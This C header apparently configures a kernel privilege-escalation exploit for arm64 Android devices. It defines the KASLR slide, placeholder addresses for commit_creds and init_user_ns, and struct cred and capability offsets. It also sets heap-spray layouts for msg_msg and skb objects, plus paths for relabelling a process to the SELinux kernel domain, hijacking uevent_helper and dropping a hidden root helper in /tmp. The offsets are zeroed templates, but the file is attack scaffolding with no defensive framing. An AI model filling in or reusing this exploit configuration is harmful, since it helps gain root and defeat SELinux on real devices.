#ifndef COMBO_TARGET_H
#define COMBO_TARGET_H

#define CM_KERNEL_TAG                   0xffffULL
#define CM_KASLR_ALIGN                  0x200000ULL
#define CM_KASLR_MAX_SLIDE              0x40000000ULL
#define CM_TEXT_BASE                    0xffffffc008010000UL

#define CM_BOOT_ID_PATH                 "/proc/sys/kernel/random/boot_id"
#define CM_SELINUX_ENFORCE_PATH         "/sys/fs/selinux/enforce"
#define CM_SELINUX_ATTR_PATH            "/proc/self/attr/current"
#define CM_SELINUX_DOMAIN_LABEL         "u:r:kernel:s0"
#define CM_UEVENT_HELPER                "/sys/kernel/uevent_helper"
#define CM_UEVENT_TRIGGER               "/sys/class/net/lo/uevent"
#define CM_ROOT_ONLY_PATH               "/data/system/users/0.xml"
#define CM_ROOT_HELPER_PATH             "/tmp/.uar-combo-helper"
#define CM_SHELL_PATH                   "/system/bin/sh"

#define CM_STOCK_NFULNL_LOGGER          0x0UL
#define CM_NFULNL_LOGGER_IMAGE_OFF      0x0UL

#define CM_STOCK_ANON_PIPE_BUF_OPS      0x0UL
#define CM_STOCK_COMMIT_CREDS           0x0UL
#define CM_STOCK_ROOT_USER              0x0UL
#define CM_STOCK_INIT_USER_NS           0x0UL
#define CM_STOCK_INIT_UCOUNTS           0x0UL
#define CM_STOCK_INIT_GROUPS            0x0UL
#define CM_STOCK_SECURITY               0x0UL

#define CM_OFF_SKB_DESTRUCTOR           0x0000U
#define CM_OFF_SKB_SK                   0x0000U
#define CM_OFF_SKB_HEAD                 0x0000U
#define CM_OFF_SKB_DATA                 0x0000U
#define CM_OFF_SKB_TRUESIZE             0x0000U
#define CM_OFF_SKB_USERS                0x0000U
#define CM_SKB_FCLONE_BYTES             0x0000U
#define CM_OFF_SKB_FCLONE               0x0000U
#define CM_OFF_SKB_FCLONE_REF           0x0000U
#define CM_SKB_FCLONE_ORIG              0x00U

#define CM_OFF_CRED_USAGE               0x0000U
#define CM_OFF_CRED_UID                 0x0000U
#define CM_OFF_CRED_GID                 0x0000U
#define CM_OFF_CRED_EUID                0x0000U
#define CM_OFF_CRED_EGID                0x0000U
#define CM_OFF_CRED_FSUID               0x0000U
#define CM_OFF_CRED_FSGID               0x0000U
#define CM_OFF_CRED_CAP_INH             0x0000U
#define CM_OFF_CRED_CAP_PRM             0x0000U
#define CM_OFF_CRED_CAP_EFF             0x0000U
#define CM_OFF_CRED_CAP_BSET            0x0000U
#define CM_OFF_CRED_SECURITY            0x0000U
#define CM_OFF_CRED_USER                0x0000U
#define CM_OFF_CRED_USER_NS             0x0000U
#define CM_OFF_CRED_UCOUNTS             0x0000U
#define CM_OFF_CRED_GROUP_INFO          0x0000U
#define CM_SIZEOF_CRED                  0x0000U

#define CM_MSG_MSG_HEADER               0x0000U
#define CM_MSG_MSG_TYPE_OFFSET          0x0000U
#define CM_FAKE_OBJECT_OFFSET           0x0000U

#define CM_OFF_SELINUX_SID              0x0000U
#define CM_OFF_SELINUX_OSID             0x0000U
#define CM_SELINUX_SID_KERNEL           0x00000001U

#define CM_OFF_TCP6_PINET6              0x0000U
#define CM_OFF_IPV6_PINFO_PKTOPTIONS    0x0000U
#define CM_TCPV6_OBJECT_BYTES           0x0000U
#define CM_TCPV6_OBJECTS_PER_SLAB       0x0
#define CM_CRED_OBJECT_BYTES            0x0UL

#define CM_CAP_FULLSET                  0x1ffffffffffULL

#define CM_STOCK_SOCK_RFREE             0x0UL
#define CM_OFF_SOCK_PROT                0x0000U
#define CM_OFF_SOCK_RMEM_ALLOC          0x0000U
#define CM_OFF_SOCK_FORWARD_ALLOC       0x0000U
#define CM_OFF_PROTO_MEMORY_ALLOCATED   0x0000U

#define CM_OFF_MSG_TS                   0x0000U

#define CM_WMSG_TEXT                    976U
#define CM_WMSG_SLOT                    0x400UL
#define CM_WMSG_SLOTS                   4
#define CM_WPRIM_GOAL_TS                0x4000U

#define CM_VMEMMAP_BASE                 0x0UL
#define CM_VMEMMAP_RANGE                0x0UL
#define CM_STRUCT_PAGE_BYTES            0x0UL
#define CM_DIRECT_MAP_BASE              0x0UL
#define CM_PAGE_SHIFT                   12U

#endif